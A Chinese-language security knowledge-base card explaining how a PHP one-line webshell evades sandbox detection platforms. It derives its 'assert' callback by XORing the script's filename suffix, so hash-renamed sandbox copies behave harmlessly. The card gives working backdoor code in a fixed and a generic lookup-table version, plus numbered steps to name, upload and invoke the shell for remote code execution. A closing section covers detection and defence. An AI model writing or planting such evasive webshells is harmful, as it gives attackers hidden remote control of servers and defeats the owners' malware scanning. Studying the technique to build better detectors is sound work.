---
id: web-php-rce-webshell-sandbox-rename-fileinfo-differential-evasion
title: 沙盒检测绕过——利用检测平台重命名脚本：回调函数名由 substr(__FILE__,-5,-4) 异或生成 assert，重命名后试执行无法复现
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-sandbox-filename-differential
tags:
- php
- webshell
- av-bypass
- dynamic-detection
- sandbox
- filename
- xor
- info-asymmetry
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:57:32+08:00'
  notes: 已对照原文（含20张截图）核对：检测平台按哈希重命名上传脚本（图15 9705a10d69f731f41c45f8a6324088ef.php）、substr(__FILE__,-5,-4) 末位字符与 hex2bin 异或得 assert、scanner.php 硬编码末位 r 复测不检出均与原文一致；把原文未说明原因处改为『原文未说明原因』。与同文 header 派生卡 dedup 判 likely_duplicate 系同文高相似，机制不同（文件名派生 vs 请求头派生），两卡均保留。未实机复现。
url: /docs/web/php/rce/web-php-rce-webshell-sandbox-rename-fileinfo-differential-evasion/
draft: false
kb_aliases:
- __FILE__ 末位异或 assert
- 文件名派生回调名
- 沙盒重命名差异
- 上传重命名 绕过动态检测
- 信息不对称 webshell
---

## 一句话结论

在线沙盒型 Webshell 检测会把上传脚本按哈希重命名后再试执行；若一句话木马的回调函数名（assert）由脚本自己的文件名派生——`substr(__FILE__,-5,-4)` 取 `.php` 前最后一个字符，再与固定 hex 异或——重命名后派生出的就不是 assert，沙盒里后门动作无法复现、被判安全；而真实服务器上文件名可控（如以 s 结尾），攻击者客户端连接时照常执行代码。

## 原理

- **沙盒检测的原理**：把上传脚本放进安全沙盒试执行、观察行为，几乎任何混淆的 webshell 在被执行时都会露出后门动作（原文实测普通回调一句话被某在线沙盒查杀平台检出为后门）。
- **平台的破绽（重命名）**：原文观察到该平台会把上传文件按内容哈希重命名（形如 `9705a10d69f731f41c45f8a6324088ef.php`）后再执行，说明它先重命名、再在沙盒中试执行。
- **文件名派生回调名**：`substr(__FILE__,-5,-4)` 返回当前脚本文件名 `.php` 前的最后 1 个字符（`test.php`→`t`，`xxs.php`→`s`）。把它拼上 `"class"` 得 6 字符，再与 `hex2bin("12101f040107")` 逐字节异或：`"sclass" ^ 0x12 10 1f 04 01 07 = "assert"`。脚本名被平台重命名为哈希后末位字符改变 → 异或结果不再是 assert → 试执行时不发生断言执行 → 检测不到后门。真实服务器上脚本名以 s 结尾时，`$f` 恒为 "assert"。
- **通用化与二次实测**：原文给出 `$trick` 查找表把任意末位字符映射为 hex 前缀，`pack("H*", $trick[$key]."3f120b1655") ^ ($key."Land!")` 恒得 assert——但通用版被该平台检出（原文未说明原因，只以 scanner.php 硬编码末位 r 复测不再检出作对照）；把脚本名定为 scanner.php、硬编码末位字符 `r`（前缀 `"13"`）后，平台不再检出，印证了"重命名 → 派生值变化 → 无法复现"的推测。
- **前提**：攻击者能预知/控制脚本名的最后一个字符（自定义上传名、固定命名规则）。
- **边界**：只针对"重命名后试执行"的动态检测；若平台保留原名或在符号层面求值则不成立；同时该手法在静态层面也顺带隐藏了 assert 字面量。

## 触发条件

- 检测方是"重命名上传文件 → 沙盒试执行"型动态 Webshell 检测平台；
- 脚本名最后一位字符可控或可预知（上传接口保留文件名，或按已知规则命名）；
- PHP 可调用 substr/hex2bin/pack，且 assert 可按字符串执行（PHP <7.2）。

## 利用步骤

1. 脚本名取以 `s` 结尾（如 `abcds.php`），使 `substr(__FILE__,-5,-4)` 为 `s`；
2. 写入如下一句话（回调函数名由文件名派生）；
3. 上传到目标；沙盒平台重命名为哈希后试执行不触发 assert，判安全；
4. 客户端连接真实路径 `abcds.php?pw0rd=phpinfo();` 正常执行。

## PoC

```php
<?php
$password = "pw0rd";
${"pw0rd"} = substr(__FILE__,-5,-4) . "class";   // 脚本名末位须为 s → "sclass"
$f = $pw0rd ^ hex2bin("12101f040107");           // "sclass" ^ 0x12101f040107 = "assert"
array_intersect_uassoc(array($_REQUEST[$password] => ""), array(1), $f);
?>
```

通用版（原文，任意末位字符查表换 hex 前缀；该通用版反被平台检出，仅作原理说明）：

```php
$key = substr(__FILE__,-5,-4);
${"pw0rd"} = $key."Land!";
$trick = array(
    "0" => "51", "1" => "50", "2" => "53", "3" => "52", "4" => "55", "5" => "54", "6" => "57", "7" => "56", "8" => "59",
    "9" => "58", "a" => "00", "b" => "03", "c" => "02", "d" => "05", "e" => "04", "f" => "07", "g" => "06", "h" => "09",
    "i" => "08", "j" => "0b", "k" => "0a", "l" => "0d", "m" => "0c", "n" => "0f", "o" => "0e", "p" => "11", "q" => "10",
    "r" => "13", "s" => "12", "t" => "15", "u" => "14", "v" => "17", "w" => "16", "x" => "19", "y" => "18", "z" => "1b",
    "A" => "20", "B" => "23", "C" => "22", "D" => "25", "E" => "24", "F" => "27", "G" => "26", "H" => "29", "I" => "28",
    "J" => "2b", "K" => "2a", "L" => "2d", "M" => "2c", "N" => "2f", "O" => "2e", "P" => "31", "Q" => "30", "R" => "33",
    "S" => "32", "T" => "35", "U" => "34", "V" => "37", "W" => "36", "X" => "39", "Y" => "38", "Z" => "3b",
);
$f = pack("H*", $trick[$key]."3f120b1655") ^ $key."Land!";
array_intersect_uassoc(array($_REQUEST[$password] => ""), array(1), $f);
```

## 变体与关联

- [[web-php-rce-webshell-header-derived-callback-sandbox-asymmetry]]：同文另一条沙盒绕过路线——回调函数名取自请求头（Accept/Cookie/Referer），利用沙盒请求缺该头。
- [[web-php-rce-webshell-callback-sink-mining-manual-keywords]]：同文的冷门回调 sink 挖掘法。
- [[web-php-rce-webshell-environment-differential-evasion]]：环境差异免杀（$_SERVER 排序 / QUERY_STRING / $GLOBALS / 函数表下标）。
- 边界：文件名末位字符不可控时退回请求头差异路线。

## 检测与防御

- 检测：沙盒试执行时保留原文件名与目录、补齐常见请求头并对多种文件名结尾做差分试执行；静态特征关注 `__FILE__` 与 `substr(...,-5,-4)`/`hex2bin`/`pack("H*")` 组合参与函数名拼接的形态。
- 防御：动态检测应在与原环境一致的命名/请求条件下运行；上传接口随机化并固定文件名为真实响应名、禁写可执行脚本；`disable_functions` 与 `zend.assertions=-1`。
